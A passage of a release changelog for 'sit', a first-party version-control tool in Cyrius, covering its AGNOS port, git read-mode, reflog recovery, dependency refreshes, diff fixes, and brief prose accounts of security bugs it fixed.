  rmdir shapes the stdlib doesn't yet cover:
  - `src/util.cyr` — `sf_stat`→`xstat`, `sf_unlink`→`xunlink`, `sf_mkdir` +
    `ensure_dir`→`sit_mkdir`, `sf_rmdir`→`sit_rmdir`.
  - `src/sign.cyr` (signing-key create), `src/object_db.cyr` (owl tempfile),
    `src/wire_https.cyr` (known-hosts write) — raw `sys_open`→`file_open`
    (Linux/macOS mode + `O_EXCL` preserved verbatim; agnos maps flags→`AO_*`).
  - `src/object_db.cyr` — three direct `sys_unlink(tmppath)`→`xunlink`.
  - `src/validate.cyr` `path_is_symlink` / `path_lstat_kind` and
    `src/serve.cyr` serve-token perm check — the raw Linux `newfstatat` (#262)
    now has an `#ifdef CYRIUS_TARGET_AGNOS` branch using length-carrying
    `sys_stat` (agnos has no lstat — symlink detection degrades to its
    following-`stat`, an accepted degradation matching darshini's fallback).
  Directory enumeration (`sf_dir_list`→stdlib `dir_list`) already carried an
  agnos branch (cyrius 6.2.23), so it was left as-is. **Linux/macOS behaviour is
  byte-identical** (every agnos branch is `#`-guarded; non-agnos falls through
  to the prior call). Verified: `cyrius test` 273/273, and `init` / `add` /
  `status` run under mirshi (`--root`) on the agnos binary — the object-write
  path is unblocked by the patra `1.12.9` bump (see Changed). (A patra readback
  under mirshi can still surface `patra: cannot read header` — patra's
  `patra_hdr_read` expects a single full-page 16 KB `sys_read`, fragile against
  mirshi's partial reads; that is a patra/mirshi concern, not sit's call-shape.)

## [1.3.3] — 2026-07-08 — AGNOS SSH-transport gating + cyrius `6.4.21`

Closes the last AGNOS compile blocker in the wire layer and refreshes the toolchain to the current
cyrius line. `1.3.2` made the whole library repo-root-relative; the one remaining Linux-ism was the
SSH transport's `ssh`-binary spawn path (`fork`/`exec`/`access`), which a `--agnos` build hard-failed
on at `SYS_ACCESS`. AGNOS has no `fork`/`exec`/`access` (its process model is `spawn`/`execwait`, not
POSIX fork-exec), and AGNOS `sit` never shells out to `ssh` — so the fix gates the spawn path out of
the AGNOS build entirely. Unblocks `sit` in the agnos-dev docker image.

### Changed
- **Cyrius toolchain `6.3.36 → 6.4.21`** (`cyrius.cyml [package].cyrius`). The 6.4.x line adds the AGNOS
  syscall peer `lib/syscalls_x86_64_agnos.cyr` (6.4.2) — so `sys_pipe`/`sys_close`/`sys_waitpid`/
  `sys_exit` now resolve on `--agnos` — and raises the `cyrius distlib` per-module read cap 256 KB → 1 MB
  (6.4.10). sit's consumed surface (sigil `hash_data`/`hex_*`/ed25519, sankoch zlib, patra object store)
  is unchanged; git-crate dep pins (sakshi/sankoch/sigil/patra) held. `cyrius.lock` re-resolved.

### Fixed
- **`src/wire_ssh.cyr` — AGNOS `--agnos` build hard-failed at `undefined variable 'SYS_ACCESS'`.** Two
  distinct AGNOS-target gaps, gated two ways:
  - `_ssh_find_binary`'s `access(2, X_OK)` executability probe (`syscall(SYS_ACCESS, …)`) — `SYS_ACCESS`
    is undefined on AGNOS. An undefined *variable* is an **eager** name-resolution error (fires on every
    compiled fn, reachable or not), so a `#ifndef CYRIUS_TARGET_AGNOS` guard removes the reference. The
    `access(X_OK)` executability semantics are preserved verbatim on Linux (not swapped for a weaker
    `open()` existence check).
  - `wire_ssh_open`'s spawn body (`sys_fork`/`sys_dup2`/`sys_execve`) — undefined on AGNOS and statically
    **reachable** from `main` via `wire.cyr`, so a runtime early-return can't suppress the
    reachable-undefined-function error (reachability is static over the call graph). The whole spawn body
    is `#ifdef CYRIUS_TARGET_AGNOS` → clean `return 0` (ssh:// unsupported on AGNOS) `#else <spawn> #endif`,
    textually excluding the fork/exec calls. **Linux behavior is byte-identical** (the `#else` branch is
    the prior code verbatim). Verified: `cyrius build --agnos src/main.cyr` → OK; the AGNOS binary runs
    under mirshi (`init` / `status` clean).

### Verified
- **273 unit + integration pass, 0 failed** (`cyrius test tests/sit.tcyr`); native + `--agnos` builds
  both green; `serve` capabilities stamp bumped `1.3.2 → 1.3.3` (CI version-consistency assertion).
  Both dist bundles regenerated at v1.3.3 (`dist/sit.cyr` 13620 lines, `dist/sit-read.cyr` 8748 lines —
  the read profile was stale at 1.3.1 and is now re-synced).

## [1.3.2] — 2026-07-06 — repo-root-relative FS layer (fully AGNOS-native, no `chdir` anywhere)

Completes 1.3.1's chdir-free `sit_repo_open` into a full **repo-root-relative FS layer** — ALL of sit
(object store, refs, index, reflog, serve, clone) resolves paths against an explicit repo root instead
of the process cwd. AGNOS has no `chdir`/`getcwd`/`openat` (CWD is userland-owned), so this makes the
**entire library AGNOS-compilable** (a downstream `--agnos` build hard-failed at `SYS_CHDIR`).

### Changed
- **`src/util.cyr`**: `_repo_root` (0 = Linux default → no prefix) + `sit_abs()`/`sit_abs_str()` (the one
  prefix point; absolute paths and the `.`/null root pass through unchanged) + `sit_set_repo_root()` +
  thin `sf_*` FS wrappers (`sf_exists`/`sf_write_all`/`sf_open`/`sf_read_all`/`sf_mkdir`/`sf_unlink`/
  `sf_rmdir`/`sf_stat`/`sf_dir_list`/`sf_patra_open`) that funnel repo-relative FS access through `sit_abs`.
  `ensure_dir`/`ensure_parent_dirs`/`read_file_heap` prefix internally.
- **~130 FS-access sites** across 16 `src/*.cyr` routed through the wrappers (name-swap; args unchanged).
- **All 3 `syscall(SYS_CHDIR, …)` removed** — `serve`/`clone` call `sit_set_repo_root(path)` and let
  `sit_abs` prefix; zero `SYS_CHDIR` remains (the AGNOS compile blocker).

### Behavior-preserving on Linux (verified)
- `_repo_root` defaults 0 → `sit_abs` is a no-op → paths byte-identical. **273 unit + 58 integration +
  fuzz all pass, 0 failed** — including the clone/push/shallow/`.git`-read lanes that open repos on
  *external* paths (exactly what the chdir→abs-path change touched). `dist/sit.cyr` regenerated (deterministic).

### Fixed (post-refactor, CI-caught)
- **`serve` advertised zero refs when its cwd wasn't the repo → SSH clone failed with `remote has no
  such branch`.** The ~130-site sweep routed the single-level `sf_dir_list` wrapper but missed the
  *recursive* `dir_walk` walker at three sites: `serve_emit_refs_subtree` (ref advertisement,
  `src/serve.cyr`) and `fsck_walk_refs_dir` / `fsck_collect_reflog_roots` (`src/object_db.cyr`). Each
  had a repo-root-relative `sf_exists` guard directly above a cwd-relative `dir_walk` below — so the
  guard passed while the walk read the process cwd and came up empty. Tests run with cwd = the repo,
  so it never surfaced locally; the CI `ssh clone` smoke (server cwd = `$HOME`) did. Now each walks
  `sit_abs(dir)`. Verified out-of-cwd via `serve --stdio`: refs advertise (`refs/heads/main`) and
  objects serve (`200 OK`); 273 unit tests still green.

## [1.3.1] — 2026-07-03 — chdir-free `sit_repo_open` (AGNOS-native read API)

The library `sit_repo_open` (`src/api.cyr`) no longer `chdir`s — it reads the repo at the
process's current working directory. **Behavior-preserving** for every real consumer (all pass
`sit_repo_open(".")`, where `chdir(".")` was already a no-op: owl's gutter markers, thoth's status
bar, this repo's `git_probe` integration test), and it makes the **read profile AGNOS-native**.

### Fixed
- **`sit_repo_open` dropped `syscall(SYS_CHDIR, cwd)`.** AGNOS's frozen syscall floor has no chdir
  (nor `openat`/`getcwd`), so the raw `SYS_CHDIR` reference was a hard undefined-variable error when
  a Cyrius consumer compiled `dist/sit-read.cyr` for `--agnos` — regressing that consumer's AGNOS
  build lane (e.g. thoth's, which had to sed-neutralise the line in its vendored copy). The chdir was
  never load-bearing (all consumers open the repo they are already in), so removing it is behavior-
  preserving AND lets the read API run on AGNOS. Both dist profiles regenerated.

### Changed (API contract, non-breaking in practice)
- `sit_repo_open(cwd)`'s `cwd` argument is now **advisory** — pass `"."`; reads are cwd-relative and
  it no longer changes directory. To operate on a repo elsewhere, `chdir` into it before calling (the
  CLI does this in its `cmd_*`). No consumer relied on the old chdir-by-path (all pass `"."`), so no
  migration is needed; documented on the function + in ADR 0009's stable surface.

### Notes
- 273 unit / 58 integration unchanged (git_probe verified: chdir-free open reads branch/status at cwd
  byte-correct vs `git`). serve capabilities banner + both dist profiles bumped to 1.3.1.

## [1.3.0] — 2026-07-03 — read-only dist profile (`dist/sit-read.cyr`)

A lean, read-only **`distlib` profile** for consumers that only *report* on a repo — branch / status / diff — and never write or sync: **thoth's status bar** and **owl's gutter markers**. `cyrius distlib read` (a new `[lib.read]` profile in `cyrius.cyml`) emits **`dist/sit-read.cyr`** — the same public `sit_repo_*` API, but built from only the read path (util / validate / config / reflog / git_read / git_pack / object_db / index / refs / tree / diff / commit / merge / api), dropping the signing module and the whole network stack (sign / wire / wire_http / serve). **No behavior or API change** — the only source edit is the mandatory per-release version-stamp bump in `serve_build_capabilities()` (`1.2.0` → `1.3.0`, asserted == VERSION by CI); the cut itself is driven entirely by the manifest. The full `dist/sit.cyr` is otherwise unchanged and remains the default for consumers that need the write/sync surface.

### Added

- **`[lib.read]` distlib profile → `dist/sit-read.cyr`.** 8.6k lines vs the full bundle's 13.5k. Motivated by a real consumer constraint: vendoring the *full* `dist/sit.cyr` into a Cyrius consumer drags in the network/serve code, which references stdlib globals a consumer's compile doesn't re-export (`serve`'s `HSV_REQ_BUF_SIZE`, TLS's `TLS_OK`) and the unresolved `wire_ssh` transport symbols — forcing the consumer to add shim constants and tolerate wire warnings. The read profile references **none** of those (verified: 0 refs to `HSV_REQ_BUF_SIZE` / `TLS_OK` / `wire_ssh`), so it compiles into a read-only consumer with **no shims and no wire warnings**.

### Notes

- **What the read profile keeps and why:** it retains `reflog` / `index` / `commit` / `merge` because the read-only API genuinely reaches them — `sit_repo_status` honours `.gitignore` + the index, reading `HEAD` parses its commit object into a tree, and ref resolution consults the reflog. Dropping them would silently break status/diff, so the cut is conservative: only `sign` + the network modules (`wire` / `wire_http` / `serve`) come out. Three `sign` symbols (`load_signing_seed` / `sign_commit_body` / `verify_commit_body`) remain **unresolved as dead-path placeholders**, referenced only by `commit`'s signing path which the read API never calls — the same shape as the full bundle intentionally leaving `wire_ssh` unresolved.
- **Verified downstream:** thoth vendors `dist/sit-read.cyr` (plus sankoch as its own dep) and builds clean — no shim, no wire warnings, no `too many initialized globals`. This is the artifact thoth's `0.13.0` git producer consumes.
- **Same tests, no new runtime code** — 273 unit / 58 integration / fuzz / lint green, unchanged from 1.2.0; the read profile is a subset of already-covered, already-audited modules. Both `dist/sit.cyr` and `dist/sit-read.cyr` regenerated to carry `v1.3.0`.
- **Resequencing:** the annotated/signed-tags + ref-ergonomics work previously earmarked for 1.3.0 moves to **1.4.0** (see [roadmap](docs/development/roadmap.md)).

## [1.2.0] — 2026-07-03 — `.git/` read-mode

sit reads an **existing git repository** read-only — loose objects, packfiles, and refs — behind the *same* public API it exposes for its native `.sit/` repos. A `dist/sit.cyr` consumer (thoth's status bar + tool-call diffs, owl's gutter markers) can now report branch / status / diff on a real-world git repo without shelling out to system `git`. Also folds in the cyrius 6.3.x toolchain refresh and dependency bumps carried since 1.1.0. No FFI, no libgit2 — every layer of git's on-disk format is first-party Cyrius. Design: [ADR 0011](docs/adr/0011-git-read-mode.md).

### Added

- **`.git/` read-mode (read-only).** `sit_repo_open` detects `.git/` vs `.sit/` and routes object reads + ref resolution to the right backend through a storage seam, so every layer above it (tree walk, commit parse, diff, status) stays storage-agnostic. Reads:
  - **Objects** — loose (`.git/objects/xx/…`, zlib) and **packed** (`.idx` v2 binary-search lookup, pack v2 decode, and a first-party OFS_DELTA / REF_DELTA copy-insert **delta interpreter** with recursive base chains). No new dependency: zlib is sankoch, the delta interpreter is self-written.
  - **Refs** — `.git/HEAD` (symref + detached), `.git/refs/`, and `.git/packed-refs`.
  - **Hash** — SHA-1 (git default) and SHA-256 repos (`extensions.objectFormat`); object-id width is centralised so the 20-byte / 40-hex vs 32 / 64 difference is two helpers, not scattered literals.
  - New modules `src/git_read.cyr` + `src/git_pack.cyr` (both in `[lib].modules`, ordered before `object_db.cyr`).
- **Public API (ADR 0009, additive):** `sit_repo_branch(repo)` (current branch name) and `sit_repo_status(repo)` (per-file HEAD-vs-worktree status — modified / new / deleted; honours `.gitignore`) with `sit_status_path` / `sit_status_kind` accessors. The existing `sit_repo_open` / `sit_diff_path` now work on git repos unchanged — owl's single `sit_diff_path` call and thoth's branch/status light up on real git repos with no consumer-side branching.
- CLI `sit cat-file` / `sit owl-file` read git objects (loose + packed) by oid or ref.

### Changed

- **Toolchain + dependency refresh.** cyrius `6.2.44 → 6.3.36`; sakshi `2.4.2 → 2.4.3`, sankoch `2.4.4 → 2.4.8`, sigil `3.9.4 → 3.9.9`, patra `1.12.4 → 1.12.7`. Added the `sync` stdlib module (a patra 1.12.7 transitive — its cross-handle / cross-process tail-page cache guard).

### Notes

- **273 unit / 58 integration** — git read-mode covered loose + packed (depth-5 delta chains) + refs + `packed-refs` + SHA-256 repos + a `dist/sit.cyr`-linked library-API probe — plus fuzz / lint green. Validated end-to-end against real `git`-created repos: branch / status / diff match `git status --porcelain` and `git cat-file` byte-for-byte. Single static binary, no dynamic dependencies (`ldd` → not a dynamic executable). `dist/sit.cyr` regenerated to carry `git_read` + `git_pack`.
- **Scope**: `.git/` is read-only — sit stays `.sit/`-native for its own repos; no `.git/` write-back. `sit_repo_status` is HEAD-vs-worktree (no git staging-index parsing). SHA-1 is never *computed* (objects are looked up by id), so no first-party SHA-1 is required and sit's SHA-256-only trust boundary ([ADR 0004](docs/adr/0004-sha256-only.md), scoped by 0011) is unchanged.
- **Deferred** to a future minor (new observable surface): CLI `sit status` / `log` / `diff` on git repos, and `@{N}` on git.

## [1.1.0] — 2026-06-25 — Reflog + recovery

The first post-1.0 minor: a git-compatible reflog, `@{N}` recovery resolution, the `sit reflog` command, and a reflog-aware `fsck --prune` grace period. Foundational — the recovery net that de-risks the history-rewrite tools (revert / cherry-pick / stash / rebase) queued on the roadmap. Design + invariants: [ADR 0010](docs/adr/0010-reflog-and-recovery.md), [architecture note 005](docs/architecture/005-reflog-two-line-invariant.md).

### Added

- **Reflog (`.sit/logs/`).** Every ref movement appends a git-format line — `<old64> <new64> <name> <email> <unixts> +0000\t<message>` — to a per-ref log mirroring the ref tree (`logs/HEAD`, `logs/refs/heads/<b>`, `logs/refs/remotes/<r>/<b>`). Creation uses a 64-zero old-oid; append-only, newest last. A HEAD-on-branch move logs **twice** (the branch log and `logs/HEAD`); tags are not logged (git parity). Recorded across `commit`, `reset --hard`, `merge` (fast-forward + merge commit), `checkout`, branch / `-b` create, `clone`, `pull`, and `fetch` (remote-tracking). New module `src/reflog.cyr` (in `[lib].modules`, ordered before `object_db.cyr`).
- **`<ref>@{N}` / `HEAD@{N}` resolution.** The ordinal selector resolves anywhere a revision is accepted (via `resolve_ref_name`), so `sit reset --hard HEAD@{1}` undoes the last reset and `sit log HEAD@{2}` inspects an earlier tip. Integer ordinal form only — the `@{<date>}` time form is rejected in 1.1.0.
- **`sit reflog [-n <count>] [<ref>]`.** Prints a ref's movement history newest-first (`<short-oid> <ref>@{N}: <message>`), defaulting to HEAD. Brings the command inventory to **27**.
- **`fsck --prune` grace period + `--prune-now`.** Reflog entry oids become reachability roots, so a reset-discarded tip is protected while its reflog entry exists; plus a **90-day** age window (git's `gc.reflogExpire` default) on still-dangling objects — commits dated by author timestamp, undatable trees/blobs kept. `--prune-now` forces the legacy immediate sweep (grace 0).

### Changed

- **`fsck --prune` is no longer immediate/unrecoverable.** It now honours reflog reachability plus the 90-day grace window instead of `git gc --prune=now` semantics. **Migration**: for the old immediate behaviour, use `sit fsck --prune-now`.

### Security

A pre-release multi-agent adversarial review hardened the new reflog surface before ship (11 findings confirmed, all addressed):

- **Identity sanitization** — `name`/`email` in a reflog line are now scrubbed of control bytes (LF/TAB/…) exactly like the message, so an LF in `SIT_AUTHOR_NAME` or a hand-edited config can no longer forge a second, attacker-shaped reflog entry whose new-oid `@{N}` would resolve.
- **Ref-label validation** — `sit reflog <label>` and `<base>@{N}` run the label through `refname_valid` (rejecting `..`, leading `/`, control chars, `@{`), closing a path-traversal arbitrary-file read out of `.sit/logs/`.
- **Output sanitization** — `sit reflog` scrubs the echoed short-oid and message (terminal-escape injection from a crafted/corrupt log; the S-21 class).
- **`branch -d` deletes the branch's reflog** — no orphaned log left to pin the branch's objects against `--prune` forever or corrupt a recreated branch's `@{N}`.
- **Corrupt-roots prune tripwire** — `--prune` decides "no roots" from the refs/HEAD set alone, so a stale `.sit/logs/` can't mask a wiped HEAD/refs and let prune delete a ref-only-reachable branch.

### Notes

- Build / **273 unit** / **46 integration** / fuzz (7 harnesses incl. `reflog_index` at 200k rounds, no crashes) / lint green. The integration suite's `fsck --prune` block was rewritten for the reflog-aware semantics (protection → recovery → grace → `--prune-now`), and a new CI smoke step exercises reflog + `@{N}` recovery + the prune grace window end-to-end. DCE binary **2.375 MB** (+~126 KB vs 1.0.4 — the reflog module plus fsck/refs/wire wiring), static (`ldd` → not a dynamic executable). No toolchain/dep change.
- **Deferred** (per ADR 0010): `reflog expire` / `delete` — reflog entries are currently unbounded, so reflog-protected objects persist until the log is cleared (`--prune` reclaims them only via `--prune-now` or after a manual log clear); and the `@{<date>}` selector. The same unsanitized-identity pattern exists in `commit.cyr` / `merge.cyr` object framing and is flagged for a follow-up hardening pass.

## [1.0.4] — 2026-06-25 — Ed25519 server certs + 1.0.x hygiene

First post-1.0.3 patch. No new observable surface — consumes a now-fixed upstream gap and clears accumulated drift / stale references. Headlined by Ed25519 `sit serve --tls` support, which the 1.0.3 dep bumps unblocked.

### Added

- **Ed25519 server certificates for `sit serve --tls`.** The parked `tls_native` gap (issue 2026-06-10) is fixed upstream: the root cause was sigil's X.509 parser being ECDSA/RSA-only — the server's `load_creds` rejected the Ed25519 cert (`x509_parse → CERT_INVALID`) before the handshake. Fixed in sigil 3.9.x, folded into cyrius 6.x. sit needed **no code change** (`sit serve --tls` and the https client are cert-algorithm-agnostic). Verified end-to-end: Ed25519 **and** ECDSA P-256 https clones both complete, TOFU-pin, and fsck clean. The https CI smoke now exercises both algorithms; getting-started drops the "ECDSA P-256 only" caveat; the issue is archived.
- **CI guard: serve capabilities banner must equal VERSION.** The `/sit/v1/capabilities` `"sit"` field had silently drifted to `0.8.10` through v1.0.3 (no automated check). The version-consistency step now asserts the banner literal == VERSION (with a clear message if the literal can't be located), so it can't drift again.

### Fixed

- **serve capabilities banner** corrected from `0.8.10` to track VERSION (now `1.0.4`).
- **clone default-target host scan** (`cmd_clone`, http(s) without `<dir>`): replaced a `break`-after-in-loop-`var` (a CLAUDE.md-flagged unreliable pattern) plus two dead `host_end = host_end` no-ops with a flag-driven loop. The derived dir is the bare host (port/path dropped) across all URL shapes.

### Notes

- Comment/doc accuracy sweep on touched files: `_wire_http_post` "dead code" note (now has live callers); stale version headers in `wire_http.cyr` / `wire_https.cyr` / `serve.cyr` (keep-alive v0.8.9, https v0.8.8, push v0.7.6, mTLS → 1.5.0); and `v0.7.3` dropped from two user-facing error strings.
- Still parked (verified not yet consumable against the current pins): patra `or_ignore` for **P-11** (landed only on the SQL path, can't serve the BYTES `content` column), sankoch `zlib_decompress_with_ratio_cap` + SIMD match-finder (not landed), sigil strict-fail `hex_decode` (predates the pin; nothing to consume).
- Build / **230 unit** / **40 integration** / fuzz / bench / lint green; Ed25519 + ECDSA P-256 https clones verified; `dist/sit.cyr` regenerated (`serve.cyr` + `wire_http.cyr` are `[lib].modules`). DCE binary **2.249 MB**, static (`ldd` → not a dynamic executable). No toolchain/dep change.

## [1.0.3] — 2026-06-25 — cyrius 6.2.44 toolchain refresh + dep bumps

Toolchain + dependency refresh (same shape as the v1.0.2 / v0.8.11 refreshes). No public-surface change — the full 1.0 git-parity surface stands and the CLI / `.sit/` layout / `/sit/v1/...` wire protocol / `sit_*`/`ann_*` public API remain SemVer-governed. One small required source change: the cyrius 6.2.44 stdlib retired `fl_free`'s second (size) argument, so 30 call sites were updated to the one-arg form (see below).

### Changed

- **Cyrius toolchain `6.2.25 → 6.2.44`** (pinned in `cyrius.cyml [package].cyrius`).
- **Dependencies** — sakshi `2.4.0 → 2.4.2` (minor-line), sigil `3.9.1 → 3.9.4` (minor-line within major 3 — **audit clean**, sit calls only `hash_data` / `hex_encode` / `hex_decode` / ed25519 verbs; keygen → signed-commit → `verify-commit` confirmed end-to-end), patra `1.12.0 → 1.12.4` (minor-line; no public-surface impact). **sankoch held at `2.4.4`** (already the latest tag).
- **`fl_free` arity (cyrius 6.2.44 stdlib)** — the freelist API dropped its second `size` parameter; `fl_free(ptr)` is now canonical (the allocator tracks block size internally). Updated **30 call sites** across `src/serve.cyr`, `src/wire_http.cyr`, and `src/wire_ssh.cyr` from `fl_free(ptr, cap)` to `fl_free(ptr)`. No behavior change (the size argument was already redundant); clears 30 `'fl_free' expects 1 argument, got 2` build warnings.

### Notes

- Build / test / lint / fuzz / bench green: **230/230 unit**, lint clean (only the pre-existing advisory long-line / TODO-deferral warnings), fuzz clean (6 harnesses — `zlib_decompress`, `hash_data`, `hex_decode`, `url_validators`, `ssh_url_parser`, `want_frame_decoder` 10M rounds, no crashes), bench flat. DCE binary **2.249 MB** (+~4 KB vs 1.0.2 — 6.2.44 stdlib/dep heft); `ldd` → *not a dynamic executable*.
- Remaining benign upstream build warnings, DCE-stripped: the `async_*` undefined-function refs (sandhi's async server variant, which sit's synchronous `cmd_serve` never reaches) and the large-static-data note — both originate in vendored stdlib / `lib/sandhi.cyr`, neither reachable from sit.
- `dist/sit.cyr` regenerated — `serve.cyr` and `wire_http.cyr` are `[lib].modules` source files, so the `fl_free` edits propagate into the bundle (verified no 2-arg `fl_free` remains). No public-API change.

## [1.0.2] — 2026-06-19 — cyrius 6.2.25 toolchain refresh + dep bumps

Toolchain + dependency refresh (same shape as the v0.8.11 / v0.8.6 refreshes). No `src/*.cyr` changes and no public-surface change — the full 1.0 git-parity surface stands and the CLI / `.sit/` layout / `/sit/v1/...` wire protocol / `sit_*`/`ann_*` public API remain SemVer-governed. One required manifest change: the `random` stdlib module is now declared (see below).

### Changed

- **Cyrius toolchain `6.2.2 → 6.2.25`** (pinned in `cyrius.cyml [package].cyrius`).
- **Dependencies** — sakshi `2.3.0 → 2.4.0` (minor-line), sankoch `2.3.1 → 2.4.4` (minor-line; the larger 2.x match-finder / SIMD work is still queued), sigil `3.7.13 → 3.9.1` (minor-line within major 3 — **audit clean**, sit calls only `hash_data` / `hex_encode` / `hex_decode` / ed25519 verbs; signed-commit verify confirmed end-to-end), patra `1.11.1 → 1.12.0` (minor-line; no public-surface impact).
- **`[deps].stdlib` gains `random`** — sigil 3.9.1 reworked ed25519 keypair generation to source entropy through the cyrius stdlib `random_bytes` (`lib/random.cyr`) rather than calling `getrandom` itself. Without `random` declared, that symbol is unresolved and `sit key generate` jumps to a bad address and crashes (**SIGILL**, exit 132) — caught by the signed-commit-round-trip CI smoke. Declaring `random` resolves it; the 43-line module adds `random_bytes` only and stays well under the 256-global cap.

### Fixed

- **`sit key generate` crash under sigil 3.9.1** (SIGILL / exit 132). The new sigil routes `ed25519_generate_keypair` entropy through stdlib `random_bytes`; sit's manifest didn't declare the `random` stdlib module, so the call resolved to nothing. Adding `random` to `[deps].stdlib` restores keygen; verified `key generate` → signed commit → `verify-commit` end-to-end (good signature).

### Notes

- Build / test / lint / fuzz green: **230/230 unit**, lint clean, fuzz clean (6 harnesses — `zlib_decompress`, `hash_data`, `hex_decode`, `url_validators`, `ssh_url_parser`, `want_frame_decoder` 10M rounds, no crashes). DCE binary **2.245 MB** (+~38 KB vs 1.0.1 — 6.2.25 stdlib/dep heft).
- Remaining benign upstream build warnings, DCE-stripped: the four `async_*` undefined-function refs (sandhi's async server variant, which sit's synchronous `cmd_serve` never reaches) and a `duplicate symbol 'SANDHI_CONN_OFF_FD'` (last-definition-wins) — both originate in the vendored `lib/sandhi.cyr`, neither reachable from sit. (The `random_bytes` undefined warning is gone now that `random` is declared.)
- `dist/sit.cyr` regenerated — version-stamp bump only (no `[lib].modules` source file changed). No public-API change.

## [1.0.1] — 2026-06-13 — diff: large-file Myers fallback + minimality fix

First 1.0.x patch. No new surface (per the SemVer commitment) — a diff correctness fix, a large-file capability, and a test. The headline started as the Myers fallback and ended up uncovering a latent bug in the existing DP.

### Fixed

- **`lcs_diff` produced non-minimal diffs on the 2nd+ diff in a process** (`src/diff.cyr`). The LCS dynamic-programming table relied on its base row/column being zero, but never zeroed them — true only for fresh mmap-backed pages (large tables). A small table served from the recycled `fl_alloc` freelist carried stale non-zero values, so the DP computed a too-short LCS and emitted a non-minimal diff (e.g. `delete c` + `insert c` instead of `keep c`). A single `sit diff` in a fresh process was usually fine; `sit show` of a multi-file commit, or any command diffing several files, could hit it. Now the base row/column are explicitly zeroed. Surfaced by the new Myers differential test.

### Added

- **Myers O((N+M)D) diff fallback (P-14)** (`src/diff.cyr`). Files past the LCS DP cap (>8192 lines/dim) previously refused with `diff table exceeds cap; file too large`; they now diff via a bounded greedy Myers algorithm (forward search + trace backtrack) that needs only O(N+M) working space. A large-but-similar file (small edit distance) diffs cheaply where the DP would allocate 100+ MB. Output is a valid minimal edit script in the same op-tuple format, so `cmd_diff` / `cmd_show` / `sit_diff_path` are unchanged. Bounded at edit distance 4096 (~67 MB trace ceiling); a pathologically-rewritten huge file still refuses, preserving the old behavior for that case.
- **Tests** — a `tests/sit.tcyr` differential group (**10 cases**, +50 assertions → **230**) checks `myers_diff` against the DP on minimality (equal edit distance) and reconstruction (the script rebuilds the new file); an integration gate (`tests/integration/run.sh`, **40 assertions**) diffs a 9000-line file through the fallback. Plus the **ADR-0003 no-upward-discovery** regression test (a subdir of a repo refuses `status` / `log` / `commit` with `not a sit repository`).

### Notes

- Build / test / lint / fuzz / bench green; 230 unit / 40 integration; bench flat (the base-zeroing is O(N+M) on an O(N·M) path). DCE binary 2.20 MB. `dist/sit.cyr` regenerated (`diff.cyr` is `[lib].modules`). No public-API, toolchain, or dep change. Surface-minimization (dropping sandhi) stays on hold pending an easier cyrius `stdlib`/`lib` consumption path.

## [1.0.0] — 2026-06-13 — Sovereign version control, 1.0

The first stable release. A ceremonial cut on a green [v0.9.0](#090--2026-06-13--v100-closeout--stabilization) — **no code changes from 0.9.0**, only the version stamp. sit owns the "track a codebase over time" job on AGNOS end-to-end, with every layer first-party Cyrius — no libgit2, no C, no FFI ([ADR 0001](docs/adr/0001-no-ffi-first-party-only.md)).

### What 1.0 is

- **Local VCS loop** — `init` / `add` / `rm` / `commit` / `branch` / `checkout` / `tag` / `merge` (3-way, diff3 conflict markers) / `merge-base` (full-DAG LCA) / `reset` / `log` (`--oneline`, `--graph`) / `status` / `diff` / `show` / `cat-file` / `owl-file` / `config`. **26 commands.**
- **Integrity & trust** — `fsck` (integrity + reachability + `--prune`); ed25519-signed commits + `verify-commit` (sitsig, [ADR 0002](docs/adr/0002-sitsig-not-gpgsig.md)); SHA-256 only, git-byte-compatible object framing ([ADR 0004](docs/adr/0004-sha256-only.md)).
- **Git-parity `.sitignore`** — `*` / `?` / `[...]` char classes / `**` / `!` negation / anchoring.
- **Network sync** — clone / fetch / push over `file://` / `http://` / `https://` (first-party TLS 1.3, TOFU-pinned, **no libssl**, [ADR 0007](docs/adr/0007-network-transport-security.md)) / `ssh://` (system `ssh` as a process boundary, [ADR 0008](docs/adr/0008-ssh-transport.md)); shallow clone (`--depth N`); `sit serve` host side.
- **Library export** — consumable as a Cyrius dep via `dist/sit.cyr`; the `sit_*` / `ann_*` public surface is **stable and SemVer-governed** from 1.0 on ([ADR 0009](docs/adr/0009-public-api-contract.md)).

### Stability

From 1.0.0, the CLI surface, on-disk `.sit/` layout, wire protocol (`/sit/v1/...`), and the `dist/sit.cyr` public API follow SemVer — breaking changes require a major bump with a migration note. Single statically-linked binary, **no dynamic dependencies** (`ldd` reports *not a dynamic executable*).

### Verification

Unchanged from v0.9.0: 180 unit + 33 integration assertions, fuzz clean (6 harnesses), bench flat vs the v0.8.12 baseline, lint clean, clean-from-scratch DCE build **2.204 MB**. `dist/sit.cyr` regenerated (version stamp only). Cyrius 6.2.2; sakshi 2.3.0 / sankoch 2.3.1 / sigil 3.7.13 / patra 1.11.1.

## [0.9.0] — 2026-06-13 — v1.0.0 closeout / stabilization

The stabilization pass before the v1.0.0 cut: an independent adversarial review of the v0.8.x additions (`log --graph`, `--depth` shallow clone, `merge_base`, `fsck --prune`), a whole-tree dead-code / lint / security re-scan, and one consolidation refactor. Three HIGH findings fixed; no new features. Full report: [`docs/audit/2026-06-13-audit.md`](docs/audit/2026-06-13-audit.md).

### Security

- **`sit log --graph` out-of-bounds write (memory safety)** — `_graph_join_connector` (`src/commit.cyr`) wrote the collapse seam at `buf + 2*rcol - 1`, which underflows to `buf-1` when the collapsing lane is column 0. Reachable whenever a merge's second parent (feature lane) is *strictly* newer than its first (main lane) — a common real-history shape. Guarded `if (rcol > 0)`; the same `2*x-1` seam in `_graph_merge_connector` is guarded defensively (analysis shows it can't underflow, but the invariant is now explicit). Regression test added.
- **`sit fsck --prune` data loss behind a corrupt object** — the reachability walk silently skips unreadable objects, so a single corrupt interior commit/tree orphaned its whole subgraph into the `dangling` set, and `--prune` (running before the `bad > 0` check) would permanently delete those genuinely-reachable objects. Now refuses to prune when any object is bad/unreadable, and when *every* object is unreachable (the signature of a corrupt/missing HEAD that would otherwise wipe the store).

### Fixed

- **`find_merge_base` on a cyclic/corrupt store** (`src/merge.cyr`) — falls back to a real candidate instead of reporting "no common ancestor" if a parent cycle makes `is_ancestor` mark every candidate redundant (only reachable on a corrupt store; defense-in-depth).

### Changed

- **Refactor** — extracted `commit_parents_of(hex)` (`src/commit.cyr`), consolidating the `read_object → parse_commit_body → iterate out+48 parents` boilerplate shared by `is_ancestor` and both BFS loops in `find_merge_base` (~30 lines removed). The walkers that also need the tree/timestamp/body (`walk_reachable_phased`, `print_graph`, `cmd_fsck`) keep their inline reads.
